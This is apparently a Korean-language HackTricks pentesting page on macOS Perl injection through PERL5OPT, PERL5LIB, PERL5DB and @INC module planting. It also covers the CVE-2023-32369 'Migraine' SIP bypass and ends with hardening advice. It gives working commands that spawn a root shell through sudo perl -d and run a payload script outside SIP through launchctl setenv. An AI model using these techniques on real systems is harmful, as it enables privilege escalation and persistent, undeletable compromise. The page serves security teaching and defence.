# <span class="translation-source-anchor" id="macos-perl-applications-injection"></span>macOS Perl 애플리케이션 인젝션

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-perl5opt--perl5lib-env-variable"></span>`PERL5OPT` 및 `PERL5LIB` 환경 변수 이용

환경 변수 **`PERL5OPT`** 를 사용하면 인터프리터가 시작될 때 **Perl**이 임의의 명령을 실행하도록 할 수 있습니다(대상 스크립트의 첫 번째 줄을 파싱하기 **전에도** ).  
예를 들어, 다음 스크립트를 만듭니다:

```perl:test.pl
#!/usr/bin/perl
print "Hello from the Perl script!\n";
```

이제 **환경 변수를 내보내고** **perl** 스크립트를 실행합니다:

```bash
export PERL5OPT='-Mwarnings;system("whoami")'
perl test.pl # This will execute "whoami"
```

다른 방법으로 Perl 모듈을 만들 수도 있습니다(예: `/tmp/pmod.pm`):

```perl:/tmp/pmod.pm
#!/usr/bin/perl
package pmod;
system('whoami');
1; # Modules must return a true value
```

그런 다음 환경 변수를 사용해 모듈을 자동으로 찾고 불러오게 합니다:

```bash
PERL5LIB=/tmp/ PERL5OPT=-Mpmod perl victim.pl
```

### <span class="translation-source-anchor" id="other-interesting-environment-variables"></span>그 밖의 흥미로운 환경 변수

- **`PERL5DB`** – 인터프리터를 **`-d`** (디버거) 플래그와 함께 시작하면 `PERL5DB`의 내용이 디버거 컨텍스트 *내부에서* Perl 코드로 실행됩니다.  
  권한이 있는 Perl 프로세스의 환경 변수**와** 명령줄 플래그를 모두 제어할 수 있다면 다음과 같은 작업을 할 수 있습니다:
  
  ```bash
  export PERL5DB='system("/bin/zsh")'
  sudo perl -d /usr/bin/some_admin_script.pl   # will drop a shell before executing the script
  ```

- **`PERL5SHELL`** – Windows에서 이 변수는 Perl이 셸을 실행해야 할 때 사용할 셸 실행 파일을 지정합니다. macOS에서는 관련이 없으므로 여기서는 참고용으로만 언급합니다.

`PERL5DB`에는 `-d` 스위치가 필요하지만, 자세한 문제 해결을 위해 이 플래그를 활성화한 채 *root* 권한으로 실행하는 유지 관리 또는 설치 스크립트는 흔히 볼 수 있습니다. 따라서 이 변수는 권한 상승 경로로 활용될 수 있습니다.

## <span class="translation-source-anchor" id="via-dependencies-inc-abuse"></span>의존성을 통한 방법(@INC 악용)

다음 명령을 실행하면 Perl이 검색할 포함 경로(**`@INC`**)를 확인할 수 있습니다:

```bash
perl -e 'print join("\n", @INC)'
```

macOS 13/14에서 일반적으로 다음과 같은 출력이 나타납니다:

```bash
/Library/Perl/5.30/darwin-thread-multi-2level
/Library/Perl/5.30
/Network/Library/Perl/5.30/darwin-thread-multi-2level
/Network/Library/Perl/5.30
/Library/Perl/Updates/5.30.3
/System/Library/Perl/5.30/darwin-thread-multi-2level
/System/Library/Perl/5.30
/System/Library/Perl/Extras/5.30/darwin-thread-multi-2level
/System/Library/Perl/Extras/5.30
```

반환된 폴더 중 일부는 존재하지도 않지만, **`/Library/Perl/5.30`** 은 실제로 존재하며 SIP로 *보호되지 않고* SIP로 보호되는 폴더보다 *앞에* 있습니다. 따라서 *root* 권한으로 파일을 쓸 수 있다면 악성 모듈(예: `File/Basename.pm`)을 놓아 해당 모듈을 가져오는 모든 특권 스크립트가 이 모듈을 *우선적으로* 불러오게 할 수 있습니다.

> [!WARNING]
> 여전히 `/Library/Perl`에 파일을 쓰려면 **root** 권한이 필요하며, macOS는 쓰기 작업을 수행하는 프로세스에 *전체 디스크 접근 권한*을 요청하는 **TCC** 프롬프트를 표시합니다.

예를 들어 스크립트가 **`use File::Basename;`** 을 가져온다면 공격자가 제어하는 코드를 포함하는 `/Library/Perl/5.30/File/Basename.pm`을 만들 수 있습니다.

## <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-cve-2023-32369-migraine"></span>마이그레이션 지원을 통한 SIP 우회(CVE-2023-32369 “Migraine”)

2023년 5월 Microsoft는 **CVE-2023-32369**을 공개했습니다. **Migraine**이라는 별칭이 붙은 이 사후 익스플로잇 기법을 사용하면 *root* 공격자가 **시스템 무결성 보호(SIP)를 완전히 우회**할 수 있습니다.  
취약한 구성 요소는 **`systemmigrationd`** 이며, **`com.apple.rootless.install.heritable`** 권한을 가진 데몬입니다. 이 데몬이 생성하는 모든 자식 프로세스는 해당 권한을 상속하므로 SIP 제한 **외부에서** 실행됩니다.<sup>[[1]](#references)</sup>

연구진이 확인한 자식 프로세스 중에는 Apple이 서명한 다음 인터프리터가 있습니다:<sup>[[1]](#references)</sup>

```
/usr/bin/perl /usr/libexec/migrateLocalKDC …
```

Perl은 `PERL5OPT`를 따르고 Bash는 `BASH_ENV`를 따르므로, 데몬의 *환경 변수*를 오염시키기만 해도 SIP가 적용되지 않는 컨텍스트에서 임의의 코드를 실행할 수 있습니다:<sup>[[1]](#references)[[2]](#references)</sup>

```bash
# As root
launchctl setenv PERL5OPT '-Mwarnings;system("/private/tmp/migraine.sh")'

# Trigger a migration (or just wait – systemmigrationd will eventually spawn perl)
open -a "Migration Assistant.app"   # or programmatically invoke /System/Library/PrivateFrameworks/SystemMigration.framework/Resources/MigrationUtility
```

`migrateLocalKDC`가 실행되면 `/usr/bin/perl`이 악성 `PERL5OPT` 환경 변수와 함께 시작되어 *SIP가 다시 활성화되기 전에* `/private/tmp/migraine.sh`를 실행합니다. 이 스크립트에서 페이로드를 **`/System/Library/LaunchDaemons`** 안에 복사하거나, `com.apple.rootless` 확장 속성을 지정해 파일을 **삭제 불가능하게** 만들 수 있습니다.

Apple은 macOS **Ventura 13.4**, **Monterey 12.6.6** , **Big Sur 11.7.7**에서 이 문제를 수정했지만, 이전 버전이나 패치를 적용하지 않은 시스템은 여전히 공격에 취약합니다.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="hardening-recommendations"></span>보안 강화 권장 사항

1. **위험한 변수 제거** – 권한이 높은 launchdaemon이나 cron 작업은 깨끗한 환경에서 시작해야 합니다(`launchctl unsetenv PERL5OPT`, `env -i` 등).
2. 엄격히 필요한 경우가 아니라면 **인터프리터를 루트 권한으로 실행하지 마세요** . 컴파일된 바이너리를 사용하거나 일찍 권한을 낮추세요.
3. taint 검사 활성화 시 Perl이 `PERL5OPT` 및 기타 안전하지 않은 옵션을 무시하도록 **스크립트를 `-T`(taint 모드)와 함께 제공하세요** .
4. **macOS를 최신 상태로 유지하세요** – 현재 릴리스에는 “Migraine”에 대한 패치가 모두 적용되어 있습니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Microsoft 보안 블로그 – 새로운 macOS 취약점 Migraine, 시스템 무결성 보호(SIP) 우회 가능 (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [2] [Hackyboiz – macOS: 1부 - SIP 우회](https://hackyboiz.github.io/2025/05/11/clalxk/MacOS_SIP-Bypass_en/)

{{#include ../../../banners/hacktricks-training.md}}
